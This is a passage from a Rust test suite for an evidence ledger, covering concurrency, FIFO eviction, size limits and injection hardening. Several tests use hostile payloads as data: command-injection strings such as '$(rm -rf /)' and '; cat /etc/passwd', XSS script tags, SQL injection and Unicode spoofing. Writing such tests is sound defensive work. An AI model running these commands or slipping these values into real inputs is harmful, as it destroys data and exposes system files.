            let shared_ledger = SharedEvidenceLedger::new(LedgerCapacity::new(100, 500_000));
            let mut handles = Vec::new();

            // Test concurrent append operations
            for thread_id in 0..8 {
                let ledger_clone = shared_ledger.clone();
                let handle = thread::spawn(move || {
                    for i in 0..100 {
                        let entry = EvidenceEntry {
                            schema_version: "test-v1".to_string(),
                            entry_id: None,
                            decision_id: format!("concurrent-{}-{:03}", thread_id, i),
                            decision_kind: match i % 7 {
                                0 => DecisionKind::Admit,
                                1 => DecisionKind::Deny,
                                2 => DecisionKind::Quarantine,
                                3 => DecisionKind::Release,
                                4 => DecisionKind::Rollback,
                                5 => DecisionKind::Throttle,
                                _ => DecisionKind::Escalate,
                            },
                            decision_time: "2026-04-17T10:00:00Z".to_string(),
                            timestamp_ms: 1234567890000 + (thread_id * 1000 + i) as u64,
                            trace_id: format!("concurrent-trace-{}-{:03}", thread_id, i),
                            epoch_id: (thread_id * 1000 + i) as u64,
                            payload: serde_json::json!({
                                "thread_id": thread_id,
                                "iteration": i,
                                "data": "X".repeat(100)
                            }),
                            size_bytes: 0,
                            signature: String::new(),
                            prev_entry_hash: String::new(),
                        };

                        match ledger_clone.append(entry) {
                            Ok(_) => {
                                // Append succeeded
                            }
                            Err(_) => {
                                // Append failed (acceptable under contention)
                            }
                        }

                        // Periodically take snapshots to test concurrent reads
                        if i % 20 == 0 {
                            let _ = ledger_clone.snapshot();
                        }
                    }
                });

                handles.push(handle);
            }

            // Wait for all threads to complete
            for handle in handles {
                handle.join().expect("thread should complete successfully");
            }

            // Verify ledger state after concurrent access
            let final_snapshot = shared_ledger.snapshot();

            // Should have some entries (exact count depends on eviction)
            assert!(
                final_snapshot.entries.len() <= 100,
                "should respect capacity bounds"
            );

            // Verify entries are valid
            for (entry_id, entry) in &final_snapshot.entries {
                assert!(
                    entry.decision_id.starts_with("concurrent-"),
                    "entries should be from concurrent test"
                );
                assert!(entry_id.0 > 0, "entry IDs should be positive");
            }

            // Test poison recovery by forcing a panic in a thread (if possible)
            // This is implementation-dependent and may not be testable in all cases
            let recovery_test_result = shared_ledger.append(EvidenceEntry {
                schema_version: "recovery-test".to_string(),
                entry_id: None,
                decision_id: "poison-recovery-test".to_string(),
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-04-17T10:00:00Z".to_string(),
                timestamp_ms: 1234567890000,
                trace_id: "poison-recovery-trace".to_string(),
                epoch_id: 999999,
                payload: serde_json::json!({"recovery_test": true}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            });

            // Should still work after concurrent stress testing
            assert!(
                recovery_test_result.is_ok(),
                "ledger should function after concurrent access"
            );
        }
    }

    // -- Negative-path Security Tests ---------------------------------------
    // Added 2026-04-17: Comprehensive security hardening tests

    #[test]
    fn test_security_unicode_injection_in_evidence_entry_fields() {
        use crate::security::constant_time;

        let config = EvidenceLedgerConfig {
            max_entries: 100,
            max_bytes: 1024 * 1024,
            lab_mode: false,
            enable_spill: false,
            spill_writer: None,
        };
        let mut ledger = EvidenceLedger::new(config);

        // Unicode injection attempts in various evidence entry fields
        let malicious_entries = vec![
            EvidenceEntry {
                schema_version: "evidence_v1.0\u{202E}malicious\u{202D}".to_string(), // BiDi override
                entry_id: Some("\u{200B}admin".to_string()), // Zero-width space
                decision_id: "decision\u{FEFF}001".to_string(), // Zero-width no-break space
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-01-01T00:00:00Z\u{0000}".to_string(), // Null injection
                timestamp_ms: 1000000000,
                trace_id: "trace\u{2028}admin".to_string(), // Line separator
                epoch_id: 1,
                payload: serde_json::json!({
                    "user": "safe\u{2029}admin",  // Paragraph separator
                    "action": "\u{200E}normal\u{200F}"  // LTR/RTL marks
                }),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("E\u{202C}reset".to_string()), // Pop directional formatting
                decision_id: "decision\u{0000}bypass".to_string(), // Null injection
                decision_kind: DecisionKind::Deny,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000001,
                trace_id: "\u{200B}\u{200C}\u{200D}trace002".to_string(), // Multiple zero-width chars
                epoch_id: 1,
                payload: serde_json::json!({
                    "injection": "\";alert('xss');//",  // JS injection in payload
                    "command": "$(rm -rf /)"  // Command injection
                }),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
        ];

        for malicious_entry in &malicious_entries {
            let append_result = ledger.append(malicious_entry.clone());

            match append_result {
                Ok(entry_id) => {
                    // If append succeeded, verify Unicode doesn't create security issues
                    let snapshot = ledger.snapshot();

                    // Find the appended entry
                    if let Some((stored_id, found_entry)) = snapshot
                        .entries
                        .iter()
                        .find(|(_, e)| e.decision_id == malicious_entry.decision_id)
                    {
                        assert_eq!(*stored_id, entry_id);
                        // Unicode should not create privileged identifiers
                        assert!(
                            !constant_time::ct_eq_bytes(
                                found_entry.decision_id.as_bytes(),
                                b"admin"
                            ),
                            "Unicode injection should not create admin decisions"
                        );

                        if let Some(ref entry_id_str) = found_entry.entry_id {
                            assert!(
                                !constant_time::ct_eq_bytes(entry_id_str.as_bytes(), b"admin"),
                                "Unicode injection should not create admin entry IDs"
                            );
                        }

                        assert!(
                            !constant_time::ct_eq_bytes(found_entry.trace_id.as_bytes(), b"admin"),
                            "Unicode injection should not create admin trace IDs"
                        );

                        // Null bytes should not appear in string fields
                        assert!(
                            !found_entry.decision_id.contains('\0'),
                            "Decision ID should not contain null bytes"
                        );
                        assert!(
                            !found_entry.decision_time.contains('\0'),
                            "Decision time should not contain null bytes"
                        );
                        assert!(
                            !found_entry.trace_id.contains('\0'),
                            "Trace ID should not contain null bytes"
                        );

                        // Verify payload serialization is safe
                        let payload_str = found_entry.payload.to_string();
                        assert!(
                            !payload_str.contains("alert('xss')") || payload_str.contains("\\\""),
                            "JavaScript injection should be escaped in JSON"
                        );
                    } else {
                        panic!("successful append must retain the entry in the ledger");
                    }

                    // Verify deterministic behavior with Unicode content
                    let second_result = ledger.append(malicious_entry.clone());
                    assert!(
                        second_result.is_ok(),
                        "Unicode content should be handled deterministically"
                    );
                }
                Err(error) => {
                    assert!(
                        matches!(error, LedgerError::InvalidControlCharacters { .. }),
                        "expected rejection of a NUL in a text field, got {error:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn test_security_memory_exhaustion_through_large_payloads() {
        let config = EvidenceLedgerConfig {
            max_entries: 10,
            max_bytes: 1024 * 1024, // 1MB limit
            lab_mode: false,
            enable_spill: false,
            spill_writer: None,
        };
        // Capture the limit before `config` is moved into the ledger (config is not Clone).
        let config_max_bytes = config.max_bytes;
        let mut ledger = EvidenceLedger::new(config);

        // Attempt memory exhaustion through various large payload strategies
        let exhaustion_attempts = vec![
            // Single massive JSON object
            serde_json::json!({
                "large_field": "x".repeat(2_000_000),  // 2MB string
                "type": "single_massive_field"
            }),
            // Deeply nested JSON object
            {
                let mut nested = serde_json::json!({});
                for i in 0..10000 {
                    nested[format!("level_{}", i)] = serde_json::json!({
                        "data": format!("nested_data_{}", i),
                        "more": "x".repeat(100)
                    });
                }
                nested
            },
            // Array with many elements
            serde_json::json!(
                (0..100_000)
                    .map(|i| format!("element_{}", i))
                    .collect::<Vec<_>>()
            ),
        ];

        for (i, large_payload) in exhaustion_attempts.iter().enumerate() {
            let large_entry = EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some(format!("exhaustion_test_{}", i)),
                decision_id: format!("decision_{}", i),
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000 + i as u64,
                trace_id: format!("trace_{}", i),
                epoch_id: 1,
                payload: large_payload.clone(),
                size_bytes: 0, // Let ledger compute size
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            let append_result = ledger.append(large_entry);

            match append_result {
                Ok(_) => {
                    // If append succeeded, verify resource bounds are maintained
                    let snapshot = ledger.snapshot();

                    // Verify memory bounds are respected
                    let total_size: usize =
                        snapshot.entries.iter().map(|(_, e)| e.size_bytes).sum();

                    // Should not exceed configured limits by too much
                    assert!(
                        total_size <= config_max_bytes * 2,
                        "Total size {} should not exceed 2x limit {}",
                        total_size,
                        config_max_bytes
                    );

                    // Ledger should still be functional
                    let test_entry = EvidenceEntry {
                        schema_version: "evidence_v1.0".to_string(),
                        entry_id: Some(format!("post_exhaustion_test_{}", i)),
                        decision_id: format!("post_decision_{}", i),
                        decision_kind: DecisionKind::Deny,
                        decision_time: "2026-01-01T00:01:00Z".to_string(),
                        timestamp_ms: 1000060000 + i as u64,
                        trace_id: format!("post_trace_{}", i),
                        epoch_id: 2,
                        payload: serde_json::json!({"test": "normal"}),
                        size_bytes: 0,
                        signature: String::new(),
                        prev_entry_hash: String::new(),
                    };

                    let post_result = ledger.append(test_entry);
                    assert!(
                        post_result.is_ok(),
                        "Ledger should remain functional after large payload"
                    );
                }
                Err(_) => {
                    // Graceful rejection of oversized entries is expected
                }
            }
        }
        // Test should complete without OOM
    }

    #[test]
    fn test_security_fifo_overflow_manipulation_attempts() {
        let config = EvidenceLedgerConfig {
            max_entries: 5, // Small capacity for overflow testing
            // bd-o776s: this exercises ENTRY-count FIFO; each stored entry now also carries a
            // 64-hex prev_entry_hash, so the old 1024-byte secondary budget evicted down to 2
            // before the entry cap bound. Keep the entry-count cap as the binding constraint.
            max_bytes: 1_000_000,
            lab_mode: false,
            enable_spill: false,
            spill_writer: None,
        };
        let mut ledger = EvidenceLedger::new(config);

        // Fill ledger to capacity
        for i in 0..5 {
            let entry = EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some(format!("initial_{}", i)),
                decision_id: format!("decision_{}", i),
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000 + i as u64,
                trace_id: format!("trace_{}", i),
                epoch_id: 1,
                payload: serde_json::json!({"order": i}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            let result = ledger.append(entry);
            assert!(result.is_ok(), "Initial fill should succeed");
        }

        // Verify initial state
        let initial_snapshot = ledger.snapshot();
        assert_eq!(initial_snapshot.entries.len(), 5, "Should have 5 entries");

        // Attempt overflow manipulation by adding entries with manipulated timestamps
        let overflow_entries = vec![
            // Entry with far future timestamp (attempt to avoid eviction)
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("future_entry".to_string()),
                decision_id: "future_decision".to_string(),
                decision_kind: DecisionKind::Deny,
                decision_time: "9999-12-31T23:59:59Z".to_string(), // Far future
                timestamp_ms: u64::MAX,                            // Maximum timestamp
                trace_id: "future_trace".to_string(),
                epoch_id: u64::MAX, // Maximum epoch
                payload: serde_json::json!({"priority": "high"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            // Entry with zero timestamp (attempt to be "oldest")
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("zero_entry".to_string()),
                decision_id: "zero_decision".to_string(),
                decision_kind: DecisionKind::Escalate,
                decision_time: "1970-01-01T00:00:00Z".to_string(), // Unix epoch
                timestamp_ms: 0,                                   // Zero timestamp
                trace_id: "zero_trace".to_string(),
                epoch_id: 0, // Zero epoch
                payload: serde_json::json!({"priority": "urgent"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
        ];

        for overflow_entry in overflow_entries {
            let pre_append_snapshot = ledger.snapshot();
            let oldest_decision_id = pre_append_snapshot.entries[0].1.decision_id.clone();

            let append_result = ledger.append(overflow_entry.clone());

            match append_result {
                Ok(_) => {
                    let post_append_snapshot = ledger.snapshot();

                    // FIFO should be maintained regardless of timestamp manipulation
                    assert_eq!(
                        post_append_snapshot.entries.len(),
                        5,
                        "Should maintain max capacity"
                    );

                    // Oldest entry should be evicted (FIFO semantics)
                    let oldest_still_present = post_append_snapshot
                        .entries
                        .iter()
                        .any(|(_, e)| e.decision_id == oldest_decision_id);
                    assert!(
                        !oldest_still_present,
                        "Oldest entry should be evicted regardless of timestamp manipulation"
                    );

                    // New entry should be at the end
                    let newest_entry =
                        &post_append_snapshot.entries[post_append_snapshot.entries.len() - 1];
                    assert_eq!(
                        newest_entry.1.decision_id, overflow_entry.decision_id,
                        "Newest entry should be at the end"
                    );
                }
                Err(_) => {
                    // Graceful rejection of manipulated entries is acceptable
                }
            }
        }
    }

    #[test]
    fn test_security_timestamp_manipulation_and_epoch_attacks() {
        let config = EvidenceLedgerConfig::default();
        let mut ledger = EvidenceLedger::new(config);

        // Timestamp and epoch manipulation attempts
        let manipulation_entries = vec![
            // Entry with timestamp overflow
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("overflow_test".to_string()),
                decision_id: "overflow_decision".to_string(),
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: u64::MAX, // Overflow attempt
                trace_id: "overflow_trace".to_string(),
                epoch_id: u64::MAX, // Maximum epoch
                payload: serde_json::json!({"type": "overflow"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            // Entry with timestamp in the past (replay attack)
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("replay_test".to_string()),
                decision_id: "replay_decision".to_string(),
                decision_kind: DecisionKind::Deny,
                decision_time: "1970-01-01T00:00:00Z".to_string(), // Unix epoch
                timestamp_ms: 1,                                   // Very early timestamp
                trace_id: "replay_trace".to_string(),
                epoch_id: 0, // Zero epoch
                payload: serde_json::json!({"type": "replay_attack"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            // Entry with inconsistent timestamps
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("inconsistent_test".to_string()),
                decision_id: "inconsistent_decision".to_string(),
                decision_kind: DecisionKind::Quarantine,
                decision_time: "2026-01-01T00:00:00Z".to_string(), // 2026
                timestamp_ms: 946684800000,                        // Year 2000 in milliseconds
                trace_id: "inconsistent_trace".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({"type": "inconsistent"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
        ];

        for manipulation_entry in manipulation_entries {
            let append_result = ledger.append(manipulation_entry.clone());

            match append_result {
                Ok(entry_id) => {
                    // If append succeeded, verify timestamp values are preserved
                    let snapshot = ledger.snapshot();

                    if let Some((_, found_entry)) = snapshot
                        .entries
                        .iter()
                        .find(|(_, e)| e.decision_id == manipulation_entry.decision_id)
                    {
                        // Values should be preserved exactly as provided
                        assert_eq!(
                            found_entry.timestamp_ms, manipulation_entry.timestamp_ms,
                            "Timestamp should be preserved exactly"
                        );
                        assert_eq!(
                            found_entry.epoch_id, manipulation_entry.epoch_id,
                            "Epoch ID should be preserved exactly"
                        );

                        // Entry should have valid EntryId regardless of timestamp manipulation
                        assert!(entry_id.0 > 0, "Entry ID should be positive");
                    }

                    // Ledger should maintain ordering based on insertion order, not timestamp
                    let ordered_entries = &snapshot.entries;
                    for i in 1..ordered_entries.len() {
                        // EntryId should increase monotonically (insertion order)
                        if let (Some(prev_id), Some(curr_id)) = (
                            ordered_entries[i - 1].1.entry_id.as_ref(),
                            ordered_entries[i].1.entry_id.as_ref(),
                        ) {
                            // Parse EntryIds for comparison if they follow E-XXXXXXXX format
                            if prev_id.starts_with("E-") && curr_id.starts_with("E-") {
                                let prev_num: Result<u64, _> = prev_id[2..].parse();
                                let curr_num: Result<u64, _> = curr_id[2..].parse();

                                if let (Ok(prev), Ok(curr)) = (prev_num, curr_num) {
                                    assert!(
                                        curr >= prev,
                                        "Entry IDs should increase monotonically regardless of timestamp manipulation"
                                    );
                                }
                            }
                        }
                    }
                }
                Err(_) => {
                    // Graceful rejection of extreme timestamp values is acceptable
                }
            }
        }
    }

    #[test]
    fn test_security_decision_kind_manipulation() {
        let config = EvidenceLedgerConfig::default();
        let mut ledger = EvidenceLedger::new(config);

        // Test all decision kinds to ensure no privilege escalation through enum manipulation
        let all_decision_kinds = vec![
            DecisionKind::Admit,
            DecisionKind::Deny,
            DecisionKind::Quarantine,
            DecisionKind::Release,
            DecisionKind::Rollback,
            DecisionKind::Throttle,
            DecisionKind::Escalate,
        ];

        for (i, decision_kind) in all_decision_kinds.iter().enumerate() {
            // Create entries with each decision kind
            let entry = EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some(format!("decision_test_{}", i)),
                decision_id: format!("decision_{}_{}", decision_kind.label(), i),
                decision_kind: *decision_kind,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000 + i as u64,
                trace_id: format!("trace_{}_{}", decision_kind.label(), i),
                epoch_id: 1,
                payload: serde_json::json!({
                    "decision_type": decision_kind.label(),
                    "test_index": i
                }),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            let append_result = ledger.append(entry.clone());
            assert!(
                append_result.is_ok(),
                "All decision kinds should be accepted"
            );

            // Verify decision kind is preserved correctly
            let snapshot = ledger.snapshot();
            if let Some((_, found_entry)) = snapshot
                .entries
                .iter()
                .find(|(_, e)| e.decision_id == entry.decision_id)
            {
                assert_eq!(
                    found_entry.decision_kind, entry.decision_kind,
                    "Decision kind should be preserved exactly"
                );
                assert_eq!(
                    found_entry.decision_kind.label(),
                    decision_kind.label(),
                    "Decision kind label should match"
                );
            }
        }

        // Verify JSON serialization preserves decision kinds correctly.
        // bd-o776s: snapshot entries are `(EntryId, EvidenceEntry)` pairs (EntryId serializes
        // as a bare integer), so serialize the EvidenceEntry values themselves for the
        // entry-shaped roundtrip below.
        let snapshot = ledger.snapshot();
        let entries: Vec<EvidenceEntry> = snapshot.entries.iter().map(|(_, e)| e.clone()).collect();
        let json = serde_json::to_string(&entries).expect("should serialize");

        // JSON should contain all decision kind labels
        for decision_kind in &all_decision_kinds {
            assert!(
                json.contains(decision_kind.label()),
                "JSON should contain decision kind: {}",
                decision_kind.label()
            );
        }

        // Roundtrip verification
        let parsed_entries: Vec<EvidenceEntry> =
            serde_json::from_str(&json).expect("should deserialize");
        assert_eq!(
            parsed_entries.len(),
            all_decision_kinds.len(),
            "All entries should survive roundtrip"
        );

        for (original, parsed) in all_decision_kinds.iter().zip(parsed_entries.iter()) {
            assert_eq!(
                parsed.decision_kind, *original,
                "Decision kind should survive JSON roundtrip"
            );
        }
    }

    #[test]
    fn test_security_json_payload_injection_prevention() {
        let config = EvidenceLedgerConfig::default();
        let mut ledger = EvidenceLedger::new(config);

        // JSON payload injection attempts
        let injection_payloads = vec![
            // JavaScript injection
            serde_json::json!({
                "script": "\";alert('xss');//",
                "html": "</script><script>alert('xss')</script>",
                "action": "injection_test"
            }),
            // Command injection
            serde_json::json!({
                "command": "$(rm -rf /)",
                "shell": "; cat /etc/passwd",
                "injection": "`whoami`"
            }),
            // JSON structure manipulation
            serde_json::json!({
                "normal_field": "value",
                "__proto__": {"polluted": true},
                "constructor": {"polluted": true}
            }),
            // SQL injection patterns
            serde_json::json!({
                "query": "'; DROP TABLE evidence; --",
                "where": "1=1 OR '1'='1",
                "union": "UNION SELECT * FROM secrets"
            }),
            // Control character injection
            serde_json::json!({
                "newlines": "line1\nline2\r\nline3",
                "tabs": "field1\tfield2\tfield3",
                "nulls": "data\u{0000}more\u{0000}data",
                "unicode": "\u{2028}line\u{2029}break"
            }),
        ];

        for (i, injection_payload) in injection_payloads.iter().enumerate() {
            let entry = EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some(format!("injection_test_{}", i)),
                decision_id: format!("injection_decision_{}", i),
                decision_kind: DecisionKind::Deny,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000 + i as u64,
                trace_id: format!("injection_trace_{}", i),
                epoch_id: 1,
                payload: injection_payload.clone(),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            let append_result = ledger.append(entry);
            assert!(
                append_result.is_ok(),
                "Injection payload should be stored safely"
            );

            // Verify payload is stored and serialized safely.
            // bd-o776s: snapshot entries are `(EntryId, EvidenceEntry)` pairs; serialize the
            // EvidenceEntry values so the entry-shaped roundtrip below deserializes cleanly.
            let snapshot = ledger.snapshot();
            let entries: Vec<EvidenceEntry> =
                snapshot.entries.iter().map(|(_, e)| e.clone()).collect();
            let json = serde_json::to_string(&entries).expect("should serialize");

            // JSON should escape all injection attempts
            assert!(
                !json.contains("alert('xss')") || json.contains("\\\""),
                "JavaScript injection should be escaped"
            );
            // bd-o776s: serde_json deliberately does NOT HTML-escape `<`/`>` (that is the
            // embedding layer's job); its guarantee is that injected markup stays confined to
            // a quoted JSON string and cannot break out into JSON structure. Verify that real
            // property: the serialized form must still parse to a structurally-valid array,
            // i.e. the `</script>` payload did not corrupt the JSON.
            let reparsed: serde_json::Value =
                serde_json::from_str(&json).expect("injected HTML must not break JSON structure");
            assert!(
                reparsed.is_array(),
                "HTML injection must remain contained within JSON string values"
            );
            assert!(
                !json.contains("rm -rf") || json.contains("\\"),
                "Command injection should be escaped"
            );
            assert!(
                !json.contains("DROP TABLE") || json.contains("\\"),
                "SQL injection should be escaped"
            );
            assert!(
                !json.contains("\n") || json.contains("\\n"),
                "Newline injection should be escaped"
            );
            assert!(
                !json.contains("\r") || json.contains("\\r"),
                "Carriage return injection should be escaped"
            );
            assert!(
                !json.contains("\t") || json.contains("\\t"),
                "Tab injection should be escaped"
            );
            assert!(
                !json.contains("\u{0000}") || json.contains("\\u0000"),
                "Null injection should be escaped"
            );

            // Roundtrip should preserve structure but escape dangerous content
            let parsed_entries: Vec<EvidenceEntry> =
                serde_json::from_str(&json).expect("should deserialize safely");

            assert!(
                parsed_entries.len() > 0,
                "Should have entries after injection test"
            );

            // Find the injection test entry
            if let Some(found_entry) = parsed_entries
                .iter()
                .find(|e| e.decision_id.contains(&format!("injection_decision_{}", i)))
            {
                // Payload should be preserved as JSON but safely escaped
                assert!(
                    found_entry.payload.is_object() || found_entry.payload.is_string(),
                    "Payload structure should be preserved"
                );
            }
        }
    }

    #[test]
    fn test_security_entry_id_tampering_resistance() {
        let config = EvidenceLedgerConfig::default();
        let mut ledger = EvidenceLedger::new(config);

        // Attempt entry ID tampering
        let tampered_entries = vec![
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("E-00000000".to_string()), // Attempt to use low ID
                decision_id: "tampered_decision_1".to_string(),
                decision_kind: DecisionKind::Admit,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000000,
                trace_id: "tampered_trace_1".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({"tamper": "low_id"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("E-99999999".to_string()), // Attempt to use high ID
                decision_id: "tampered_decision_2".to_string(),
                decision_kind: DecisionKind::Deny,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000001,
                trace_id: "tampered_trace_2".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({"tamper": "high_id"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("ADMIN-ENTRY".to_string()), // Attempt privileged ID format
                decision_id: "tampered_decision_3".to_string(),
                decision_kind: DecisionKind::Escalate,
                decision_time: "2026-01-01T00:00:00Z".to_string(),
                timestamp_ms: 1000000002,
                trace_id: "tampered_trace_3".to_string(),
                epoch_id: 1,
                payload: serde_json::json!({"tamper": "admin_format"}),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            },
        ];

        let mut returned_entry_ids = vec![];

        for tampered_entry in tampered_entries {
            let append_result = ledger.append(tampered_entry.clone());

            match append_result {
                Ok(returned_entry_id) => {
                    returned_entry_ids.push(returned_entry_id);

                    // Verify entry ID tampering doesn't affect ledger integrity
                    let snapshot = ledger.snapshot();

                    if let Some((authoritative_id, found_entry)) = snapshot
                        .entries
                        .iter()
                        .find(|(_, e)| e.decision_id == tampered_entry.decision_id)
                    {
                        // Entry should be stored with correct data
                        assert_eq!(found_entry.decision_id, tampered_entry.decision_id);
                        assert_eq!(found_entry.decision_kind, tampered_entry.decision_kind);

                        // bd-o776s: the ledger's AUTHORITATIVE identity is the monotonic
                        // EntryId it assigns (the snapshot tuple key), not the client-supplied
                        // `entry_id` metadata field. A tampered "ADMIN-ENTRY" field is preserved
                        // verbatim as opaque metadata but confers no privilege — identity comes
                        // from the ledger-assigned id, which equals the id returned by append.
                        assert_eq!(
                            *authoritative_id, returned_entry_id,
                            "Ledger identity must come from the assigned EntryId, not the \
                             tampered client entry_id field"
                        );
                    }
                }
                Err(_) => {
                    // Graceful rejection of tampered entry IDs is acceptable
                }
            }
        }

        // Returned entry IDs should be monotonically increasing regardless of input tampering
        for i in 1..returned_entry_ids.len() {
            assert!(
                returned_entry_ids[i].0 > returned_entry_ids[i - 1].0,
                "Returned entry IDs should increase monotonically despite tampering attempts"
            );
        }
    }

    #[test]
    fn test_security_concurrent_evidence_access_under_stress() {
        use std::sync::Arc;
        use std::thread;

        let config = EvidenceLedgerConfig {
            max_entries: 1000,
            max_bytes: 10 * 1024 * 1024, // 10MB
            lab_mode: false,
            enable_spill: false,
            spill_writer: None,
        };
        let ledger = Arc::new(SharedEvidenceLedger::new(config));
        let mut handles = vec![];

        // Spawn aggressive concurrent access
        for thread_id in 0..20 {
            let ledger_clone = Arc::clone(&ledger);

            let handle = thread::spawn(move || {
                let mut thread_results = vec![];

                // Each thread performs multiple operations
                for operation in 0..50 {
                    match operation % 4 {
                        0 => {
                            // Append normal entry
                            let entry = EvidenceEntry {
                                schema_version: "evidence_v1.0".to_string(),
                                entry_id: Some(format!("thread_{}_op_{}", thread_id, operation)),
                                decision_id: format!("decision_{}_{}", thread_id, operation),
                                decision_kind: DecisionKind::Admit,
                                decision_time: "2026-01-01T00:00:00Z".to_string(),
                                timestamp_ms: 1000000000 + (thread_id * 1000 + operation) as u64,
                                trace_id: format!("trace_{}_{}", thread_id, operation),
                                epoch_id: 1,
                                payload: serde_json::json!({
                                    "thread_id": thread_id,
                                    "operation": operation,
                                    "data": format!("concurrent_data_{}", operation)
                                }),
                                size_bytes: 0,
                                signature: String::new(),
                                prev_entry_hash: String::new(),
                            };

                            let result = ledger_clone.append(entry);
                            thread_results.push(("append", result.is_ok()));
                        }
                        1 => {
                            // Take snapshot
                            let snapshot = ledger_clone.snapshot();
                            thread_results.push(("snapshot", snapshot.entries.len() > 0));
                        }
                        2 => {
                            // Append large entry
                            let large_entry = EvidenceEntry {
                                schema_version: "evidence_v1.0".to_string(),
                                entry_id: Some(format!(
                                    "large_thread_{}_op_{}",
                                    thread_id, operation
                                )),
                                decision_id: format!("large_decision_{}_{}", thread_id, operation),
                                decision_kind: DecisionKind::Quarantine,
                                decision_time: "2026-01-01T00:00:00Z".to_string(),
                                timestamp_ms: 1000000000 + (thread_id * 1000 + operation) as u64,
                                trace_id: format!("large_trace_{}_{}", thread_id, operation),
                                epoch_id: 1,
                                payload: serde_json::json!({
                                    "large_data": "x".repeat(1000),  // 1KB payload
                                    "thread_id": thread_id,
                                    "operation": operation
                                }),
                                size_bytes: 0,
                                signature: String::new(),
                                prev_entry_hash: String::new(),
                            };

                            let result = ledger_clone.append(large_entry);
                            thread_results.push(("large_append", result.is_ok()));
                        }
                        3 => {
                            // Rapid snapshots
                            for _ in 0..5 {
                                let _ = ledger_clone.snapshot();
                            }
                            thread_results.push(("rapid_snapshots", true));
                        }
                        _ => thread_results.push(("unexpected_operation", false)),
                    }
                }

                (thread_id, thread_results)
            });

            handles.push(handle);
        }

        // Collect all results
        let mut all_results = vec![];
        for handle in handles {
            let (thread_id, thread_results) = handle.join().expect("thread should not panic");
            all_results.push((thread_id, thread_results));
        }

        // Verify concurrent operations completed successfully
        for (thread_id, thread_results) in all_results {
            let success_count = thread_results
                .iter()
                .filter(|(_, success)| *success)
                .count();

            assert!(
                success_count > 0,
                "Thread {} should have at least some successful operations",
                thread_id
            );

            // Verify thread had reasonable success rate
            let success_rate = success_count as f64 / thread_results.len() as f64;
            assert!(
                success_rate > 0.5,
                "Thread {} should have >50% success rate, got {:.2}%",
                thread_id,
                success_rate * 100.0
            );
        }

        // Verify ledger integrity after stress test
        let final_snapshot = ledger.snapshot();
        assert!(
            final_snapshot.entries.len() > 0,
            "Should have entries after stress test"
        );
        assert!(
            final_snapshot.entries.len() <= 1000,
            "Should respect max_entries limit"
        );

        // Verify entries are still well-formed
        for (_, entry) in &final_snapshot.entries {
            assert!(
                !entry.decision_id.is_empty(),
                "Decision ID should not be empty"
            );
            assert!(!entry.trace_id.is_empty(), "Trace ID should not be empty");
            assert!(entry.timestamp_ms > 0, "Timestamp should be positive");
        }
    }

    #[test]
    fn test_security_size_budget_manipulation() {
        let config = EvidenceLedgerConfig {
            max_entries: 100,
            max_bytes: 1024, // Small byte limit
            lab_mode: false,
            enable_spill: false,
            spill_writer: None,
        };
        // Capture the limit before `config` is moved into the ledger (config is not Clone).
        let config_max_bytes = config.max_bytes;
        let mut ledger = EvidenceLedger::new(config);

        // Attempt size budget manipulation
        let manipulation_entries = vec![
            // Entry claiming zero size but containing large payload
            EvidenceEntry {
                schema_version: "evidence_v1.0".to_string(),
                entry_id: Some("size_lie_1".to_string()),
                decision_id: "size_manipulation_1".to_string(),
                decision_kind: DecisionKind::Admit,
